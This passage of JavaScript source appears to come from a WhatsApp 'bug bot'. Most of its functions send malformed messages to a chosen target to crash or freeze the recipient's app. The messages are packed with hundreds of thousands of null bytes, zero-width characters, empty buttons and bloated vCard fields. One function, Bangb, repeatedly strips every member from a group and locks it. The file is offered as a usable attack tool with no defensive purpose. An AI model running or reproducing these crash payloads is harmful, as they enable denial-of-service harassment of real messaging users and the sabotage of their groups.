      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: {
              text: "祭祀 ⃟༑KANDI 精神"
            },
            footer: {
              text: " ⃟༑KANDI"
            },
            contextInfo: {},
            nativeFlowMessage: {
              buttons: [
                {
                  name: "booking_confirmation",
                  buttonParamsJson: JSON.stringify({
                    booking_id: " ⃟༑KANDI",
                    status: "confirmed",
                    business_name: "✩",
                    service_name: "x",
                    appointment_time: "2026-04-28T10:00:00Z",
                    customer: {
                      name: " ⃟༑KANDI  (!!!) ",
                      phone: "13135550666"
                    }
                  })
                }
              ],
              messageParamsJson: "{".repeat(6666)
            }
          }
        }
      }
    },
    ptcp ? { participant: { jid: target } } : {}
  );
}

async function ofmcrl_group(sock, target) {
  for (let z = 0; z < 60; z++) {
    
  await sock.relayMessage(
    target,
    {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "1@newsletter",
            newsletterName: "ꦽ".repeat(60000),
            jpegThumbnail: "",
            caption: "ꦽ".repeat(60000),
            inviteExpiration: Date.now() * 999e+2
          }
        }
      },
      nativeFlowMessage: {
        messageParamsJson: "{}",
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: "{}"
          }
        ]
      },
      contextInfo: {
        mentionedJid: Array.from(
          { length: 1000 },
          () => `13135550007@s.whatsapp.net`
        )
      },
    },
    {}
  );
   
      await sleep(1000);
      
    let tagMeta = Array.from(
      { length: 1000 },
      () => `13135550007@s.whatsapp.net`
    );
    const x = generateWAMessageFromContent(target, {
      ptvMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/620054416_3852114991764617_2631483295655159819_n.enc?ccb=11-4&oh=01_Q5Aa4QGKXRyOkmWHnu-gsRiPTO-esYHqwg7sCzOhzmv1o04tBw&oe=6A048B31&_nc_sid=5e03e0&mms3=true",
        mimetype: "video/mp4",
        fileSha256: "oCD8z5XCtlvSP23UPbDbEGlR4cZ/ZpDHCPYiUzlP890=",
        fileLength: 409442,
        seconds: 4,
        mediaKey: "99ol5xpojBVUxPRXSdfcRkvo3KtGlLtuQe9XcC93iMY=",
        height: 480,
        width: 480,
        fileEncSha256: "6h/SsT9iCK6ZRA6e9I0v145eZf02vwffTWMinttHCBc=",
        directPath: "/v/t62.7161-24/620054416_3852114991764617_2631483295655159819_n.enc?ccb=11-4&oh=01_Q5Aa4QGKXRyOkmWHnu-gsRiPTO-esYHqwg7sCzOhzmv1o04tBw&oe=6A048B31&_nc_sid=5e03e0",
        mediaKeyTimestamp: 1776090810,
        jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAArAAADAQEBAAAAAAAAAAAAAAAAAwQFAQIBAQAAAAAAAAAAAAAAAAAAAAD/2gAMAwEAAhADEAAAANrwZQxFoTL0lCdCeA2xYZ1EFp6q5AaSs4H+64hIgH159ZfFZkkOsnpqSPhPAgH00ZBZVJ0u5OgZz1njjSBiwM9QDJwKdABgB//EACkQAAICAQMDAwMFAAAAAAAAAAECAAMRBBIxEBMhIjJBBVFxFEJDYoH/2gAIAQEAAT8AjuqDLGPqrLTtqWFHdtr2HJMbRYU+owJYmAjnIi6qyo4tWJYrjIPSxxWpYxmbUnJ9kq2AAgYxzGCM+4DJgZsZ2mKFRmZhzLBWUJb5iO1BBHt+RK7BYoImrc22LUsCKEC8ERF+/EVVA8dLWRR6oyMQrAePtO2rIQBnM0zGm1qjKy72u6jMAckK0KAriWXW1cecQ/VE2cev7TTB7rO5ZMDELmtiolxZbEczQ8v+Z/MOmr24mdN3f7zSFejY7s1uMJ+ZS5pexQINwKu0BGMzU773KV/6YPplWzHzK6LaTzkCK+VzHyzlhLSXdEmqQ1WLaom5Xq3E/ERzgKT4iIij09CR8x7F8gQMgQkHGJpkNtpsIliCxSDLFejK/slKqU5yTC4RtoJhNnOfEVw7YLGP21UgxVe9sD2yqsVqAOj1q4wRG0tlRLVNO46tl65+uGPYZl2YNWhi6a20g2mV1rWMAdP/xAAUEQEAAAAAAAAAAAAAAAAAAABA/9oACAECAQE/AE//xAAUEQEAAAAAAAAAAAAAAAAAAABA/9oACAEDAQE/AE//2Q==",
        contextInfo: {
          pairedMediaType: "NOT_PAIRED_MEDIA",
          participant: target,
          mentionedJid: tagMeta,
          quotedMessage: {
            stickerMessage: {
              url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
              fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
              fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
              mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
              mimetype: "image/webp",
              directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
              fileLength: "10610",
              mediaKeyTimestamp: "1775044724",
              stickerSentTs: "1775044724091",
            }
          },
          statusAttributionType: 2,
          statusAttributions: Array.from({ length: 100000 }, () => ({
            type: 1
          })),
          remoteJid: "status@broadcast"
        },
    streamingSidecar: "wP8MhbnE2HuVfwFsiGFzm6g/mIOdReFkP1d9qAHSTEYZjj2wH7VWipWdWNUp4zOyQTIB8v1wrpJjjpQ9WyOZyCardyzc6A=="
      }
    }, {})

    await sock.relayMessage(target, x.message, {
      //participant: { jid: target }
    })
  }
}

async function AxMaker2(sock, target) {
try {
const msg = {
groupStatusMessageV2: {
message: {
nteractiveResponseMessage: {
body: {
text: "✔ - Mantan Nya Lebih Bagus",
title: "\u0000".repeat(200000),
format: "DEFAULT",
},
nativeFlowResponseMessage: {
name: "call_permission_request",
paramsJson: "\u0000".repeat(1000000),
version: 3,
}
}
}
}
};
const msg2 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
body: {
text: "✔ - Mantan Nya Lebih Bagus" + "\u200b".repeat(250000)
},
footer: {
text: "✔ - Mantan Nya Lebih Bagus"
},
nativeFlowMessage: {
buttons: [
{
name: "cta_url",
buttonParamsJson: JSON.stringify({
display_text: "OK",
url: "https://t.me/karzKyzen"
})
}
]
}
}
}
}
};
const msg3 = {
interactiveMessage: {
body: {
text: "✔ - Mantan Nya Lebih Bagus"
},
nativeFlowMessage: {
buttons: "\u3164".repeat(500000)
}
}
};
const msg4 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
header: {
title: "✔ - Mantan Nya Lebih Bagus"
},
body: {
text: "\0"
},
nativeFlowMessage: {
buttons: "\0".repeat(500000)
}
}
}
}
};
const msg5 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
body: {
text: "✔ - Mantan Nya Lebih Bagus" + "\n"
},
nativeFlowMessage: {
messageParamsJson: "[".repeat(15000),
buttons: [
{
name: "\u0000".repeat(260000) + "\x10".repeat(260000),
buttonParamsJson: "{}"
}
]
}
}
}
}
};

await sock.relayMessage(target, msg, {});
await sock.relayMessage(target, msg2, {});
await sock.relayMessage(target, msg3, {});
await sock.relayMessage(target, msg4, {});
await sock.relayMessage(target, msg5, {});
console.log("Success Sending Mantan Nya Lebih Baik To Target");
} catch (e) {
console.error("Error When Sending Mantan Nya Lebih Baik To Target:", error);
}
}

async function VvvXxxAaa(sock, target) {
  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
         header: {
        imageMessage: {
      url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
      mimetype: "image/jpeg",
      fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
      fileLength: 9999,
      height: 9999,
      width: 9999,
      mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
      fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
      directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1776937541",
      jpegThumbnail: null,
      caption: "Haii!",
      scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
      scanLengths: [
        9999999999999999999,
        9999999999999999999,
        9999999999999999999,
        9999999999999999999
      ],
      midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
    },
  },
   body: {
   text: "VxA"
},
 nativeFlowMessage: {
 buttons: Array.from({ length: 500000 }, () => ({}))
}
}
}
}
};

const Vmsg= generateWAMessageFromContent(target, msg, {});

await sock.relayMessage(target, Vmsg.message, {
  messageId: Vmsg.key.id
})

await sleep(1000);

const VxDell = {
  groupStatusMessageV2: {
message: {
interactiveMessage: {
body: {
text: "(VxA)"
},
nativeFlowMessage: {
buttons: Array.from({ length: 500000 }, () => ({}))
},
},
},
},
};

const Vcrb = generateWAMessageFromContent(target, VxDell, {});

await sock.relayMessage(target, Vcrb.message, {
messageId: Vcrb.key.id
})
}

async function sangefunc(sock, target) {
try {
const msg = {
interactiveMessage: {
body: {
text: "✘ - @watfordd"
},
nativeFlowMessage: {
buttons: "\u3164".repeat(500000)
}
}
};
const msg2 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
header: {
title: "✘ - @watfordd"
},
body: {
text: ""
},
nativeFlowMessage: {
buttons: "\0".repeat(500000)
}
}
}
}
};
const msg3 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
body: {
text: "✘ - @watfordd" + "\u200b".repeat(250000)
},
footer: {
text: "✘ - @watfordd"
},
nativeFlowMessage: {
buttons: [
{
name: "cta_url",
buttonParamsJson: JSON.stringify({
display_text: "OK",
url: "https://pornhub.com"
})
}
]
}
}
}
}
};

await sock.relayMessage(target, msg, {});
await sock.relayMessage(target, msg2, {});
await sock.relayMessage(target, msg3, {});
console.log(chalk.green("Succes Send Bug To Target"));
} catch (e) {
console.error(chalk.red("Error When Sending Bug To Target:", error));
}
}

async function iosTrashLocExtend(sock, target) {
const TrashIosx = ". ҉҈⃝⃞⃟⃠⃤꙰꙲꙱‱ᜆᢣ " + "𑇂𑆵𑆴𑆿".repeat(60000); 
   try {
      let locationMessage = {
         degreesLatitude: -9.09999262999,
         degreesLongitude: 199.99963118999,
         jpegThumbnail: null,
         name: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(15000), 
         address: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(10000), 
         url: `https://whatsappx-ios.${"𑇂𑆵𑆴𑆿".repeat(25000)}.com`, 
      }

      let extendMsg = {
         extendedTextMessage: { 
            text: "‼️⃟ ‌‌./r4Ldz`impõssible. ✩" + TrashIosx, 
            matchedText: "🧪⃟꙰。⌁ ͡ ⃰͜.ꪸꪰr4Ldz`impõssible. ✩",
            description: "𑇂𑆵𑆴𑆿".repeat(25000),
            title: "‼️⃟ ‌‌./r4Ldz`impõssible. ✩" + "𑇂𑆵𑆴𑆿".repeat(15000),
            previewType: "NONE",
            jpegThumbnail: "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",
            thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc?ccb=11-4&oh=01_Q5AaIZ5mABGgkve1IJaScUxgnPgpztIPf_qlibndhhtKEs9O&oe=680D191A&_nc_sid=5e03e0",
            thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
            thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
            mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
            mediaKeyTimestamp: "1743101489",
            thumbnailHeight: 641,
            thumbnailWidth: 640,
            inviteLinkGroupTypeV2: "DEFAULT"
         }
      }
      let msg = generateWAMessageFromContent(target, {
         viewOnceMessage: {
            message: {
               extendMsg
            }
         }
      }, {});
      let msgx = generateWAMessageFromContent(target, {
         viewOnceMessage: {
            message: {
               locationMessage
            }
         }
      }, {});
      for (let i = 0; i < 100; i++) {
      await sleep(1000);
      await sock.relayMessage('status@broadcast', msg.message, {
         messageId: msg.key.id,
         statusJidList: [target],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: target
                  },
                  content: undefined
               }]
            }]
         }]
      });
      await sock.relayMessage('status@broadcast', msgx.message, {
         messageId: msgx.key.id,
         statusJidList: [target],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: target
                  },
                  content: undefined
               }]
            }]
         }]
      });
      }
   } catch (err) {
      console.error(err);
   }
};

async function delayXcrash(sock, target) {
const msg = {
groupStatusMessageV2: {
message: {
nteractiveResponseMessage: {
body: {
text: "✘ - @watfordd",
title: "\u0000".repeat(200000),
format: "DEFAULT",
},
nativeFlowResponseMessage: {
name: "call_permission_request",
paramsJson: "\u0000".repeat(1000000),
version: 3,
}
}
}
}
};
const msg2 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
body: {
text: "✘ - @@bizzstore225" + "\u200b".repeat(250000)
},
footer: {
text: "✘ - @QUANTUM"
},
nativeFlowMessage: {
buttons: [
{
name: "cta_url",
buttonParamsJson: JSON.stringify({
display_text: "OK",
url: "https://t.me/@bizzstore225"
})
}
]
}
}
}
}
};
const msg3 = {
interactiveMessage: {
body: {
text: "✘ - @watfordd"
},
nativeFlowMessage: {
buttons: "\u3164".repeat(500000)
}
}
};
const msg4 = {
groupStatusMessageV2: {
message: {
interactiveMessage: {
header: {
title: "✘ - @QUANTUM"
},
body: {
text: "\0"
},
nativeFlowMessage: {
buttons: "\0".repeat(500000)
}
}
}
}
};

await sock.relayMessage(target, msg, {});
await sock.relayMessage(target, msg2, {});
await sock.relayMessage(target, msg3, {});
await sock.relayMessage(target, msg4, {});
console.log("Success Sending Bug To Target");
}
async function noctherHarddelay(sock, targetJid) {
    try {
        
        const msg1 = {
            viewOnceMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: " "
                        },
                        nativeFlowMessage: {
                            buttons: "one_crash_message".repeat(10000),
                              buttons:
                              "one_crash_message".repeat(30000),
                            
                            nativeFlowResponseMessage: {
                                buttons: Array.from({ length: 1236 }, () => ({}))
                            }
                        },
               nativeFlowInfo: {
                name: "single_select",
                paramsJson: JSON.stringify({
                    icon: "document",
                    title: "°deffa is here°¿",
                    sections: Array.from({ length: 5055 }, () => ({}))
                })
                      }
                    
                    }
                }
            }
        };

        const msg2 = {
              groupStatusMessageV2: {
               message: { 
                    interactiveMessage: {
                        body: {
                            text: " "
                        },
                        nativeFlowMessage: {
                            buttons: "cta_call".repeat(20000) + "cta_reply".repeat(30000),
                            nativeFlowResponseMessage: {
                                buttons: Array.from({ length: 9877 }, () => ({}))
                            },
                            messageParamsJson: "\uFDFD".repeat(30000)
                        }
                    },
                nativeFlowInfo: {
                name: "single_select",
                paramsJson: JSON.stringify({
                    icon: "document",
                    title: "°deffa is here°¿",
                    sections: Array.from({ length: 5055 }, () => ({}))
                })
          }
}
}
            
        };

        await sock.relayMessage(targetJid, msg1, {});
        await new Promise(resolve => setTimeout(resolve, 3000));
        await sock.relayMessage(targetJid, msg2, {});
        
    } catch (error) {
        console.error("❌ Error:", error);
    }
}

async function iosCtt(sock, targetJid) {
    await sock.relayMessage(
        targetJid,
        {
            contactMessage: {
                displayName: "🎭⃟༑⌁⃰NOCTHERxXYLENTxEXFOLD🐉" + "𑇂𑆵𑆴𑆿".repeat(10000),
                vcard: "BEGIN:VCARD\n" +
                    "VERSION:3.0\n" +
                    "N:;𑇂𑆵𑆴𑆿" + "𑇂𑆵𑆴𑆿".repeat(10000) + ";;;\n" +
                    "FN:𑇂𑆵𑆴𑆿" + "𑇂𑆵𑆴𑆿".repeat(10000) + "\n" +
                    "NICKNAME:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "ORG:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "TITLE:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "item1.TEL;waid=6287873499996:+62 878-7349-9996\n" +
                    "item1.X-ABLabel:Telepon\n" +
                    "item2.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "item2.X-ABLabel:Kantor\n" +
                    "item3.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "item3.X-ABLabel:Kantor\n" +
                    "item4.EMAIL;type=INTERNET:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "item4.X-ABLabel:Pribadi\n" +
                    "item5.ADR:;;𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + ";;;;\n" +
                    "item5.X-ABADR:ac\n" +
                    "item5.X-ABLabel:Rumah\n" +
                    "X-YAHOO;type=KANTOR:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "PHOTO:\n" +
                    "X-WA-BIZ-NAME:𑇂𑆵𑆴𑆿" + "ᩫᩫ".repeat(4000) + "\n" +
                    "END:VCARD",
                contextInfo: {
                    externalAdReply: {
                        automatedGreetingMessageShown: true,
                        automatedGreetingMessageCtaType: "\u0000".repeat(100000),
                        greetingMessageBody: "𝐓𝐡𝐞𝐆𝐞𝐭𝐬𝐮𝐳𝐨𝐙𝐡𝐢𝐫𝐨⁉️"
                    }
                }
            }
        },
        {
            participant: targetJid
        }
    );
}

async function rinElll(sock, targetJid) {
    const msg = {
        interactiveMessage: {
            body: {
                text: "°ganteng banget si caell🎩°¿".repeat(60000)
            },
            nativeFlowMessage: {
                buttons: [
                    { name: "one_crash_message" },
                    { name: "one_crash_message" }
                ]
            },
            nativeFlowInfo: {
                name: "single_select",
                paramsJson: JSON.stringify({
                    icon: "document",
                    title: "°si caell tamvan bet🎩°¿",
                    sections: Array.from({ length: 505555 }, () => ({}))
                })
            }
        }
    };

    const msg2 = {
        viewOnceMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "°caell ganteng🎩°¿"
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                    },
                    nativeFlowResponsMessage: {
                        buttons: [
                            { name: "one_crash_message" },
                            { name: "voice_call" },
                            {
                                name: "cta_url",
                                number_phone: "62××××××",
                                url: "https://t.me/@WHATTHISMONKEY"
                            }
                        ]
                    }
                }
            }
        }
    };

    await sock.relayMessage(targetJid, msg, {});
    await sock.relayMessage(targetJid, msg2, {});
}

async function CrashHome(sock, targetJid) {
const CrBLock = {
groupStatusMessageV2: { 
message: {
interactiveMessage: {
body: {
text: "MakLo(RcB)"
},
nativeFlowMessage: {
buttons: Array.from({ length: 500000 }, () => ({}))
},
},
},
},
};

const Crb = generateWAMessageFromContent(targetJid, CrBLock, {});

await sock.relayMessage(targetJid, Crb.message, {
messageId: Crb.key.id
})
}

async function Bangb(sock, targetJid) {
    let group = targetJid.includes("@g.us") ? targetJid : targetJid + "@g.us";
    let members = await sock.groupMetadata(group);

    for (i = 0; i < 20; i++) {
        try {
            for (let m of members.participants) {
                let id = m.id;
                if (id !== sock.user.id) {
                    await sock.groupParticipantsUpdate(groupJid, [id], "remove");
                    await new Promise(r => setTimeout(r, 15));
                }
            }

            await sock.groupParticipantsUpdate(groupJid, ["0@s.whatsapp.net"], "add");
            await new Promise(r => setTimeout(r, 10));
            await sock.groupParticipantsUpdate(groupJid, ["0@s.whatsapp.net"], "remove");

            await sock.sendMessage(groupJid, {
                text: "\u200B".repeat(3000) + "\u0000".repeat(3000) + "\u202E".repeat(1000)
            });

            await sock.groupSettingsUpdate(groupJid, "announcement", true);
            await sock.groupSettingsUpdate(groupJid, "locked", true);
        } catch (e) {}
    }
}

// ======================================= //
// WhatsApp Connect Logic
const waiting = async (ms) => new Promise(resolve => setTimeout(resolve, ms));

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}
const activeConnections = {};
const biz = {};   // Untuk WA Business
const mess = {};  // Untuk WA Messenger

function prepareAuthFolders() {
  const userId = "permenmd";
  try {
    if (!fs.existsSync(userId)) {
      fs.mkdirSync(userId, { recursive: true });
      console.log("Folder utama '" + userId + "' dibuat otomatis.");
    }

    const files = fs.readdirSync(userId).filter(file => file.endsWith('.json'));
    if (files.length === 0) {
      console.error("Folder '" + userId + "' Tidak Mengandung Session List Sama Sekali.");
      return [];
    }

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(userId, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(userId, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }

    return files; // ✅ Tambahkan return
  } catch (err) {
    console.error("Buat Folder 'permenmd' Lalu Isi Dengan Sessions.");
    safeExit();
  }
}

// === Setup VIP Folder ===
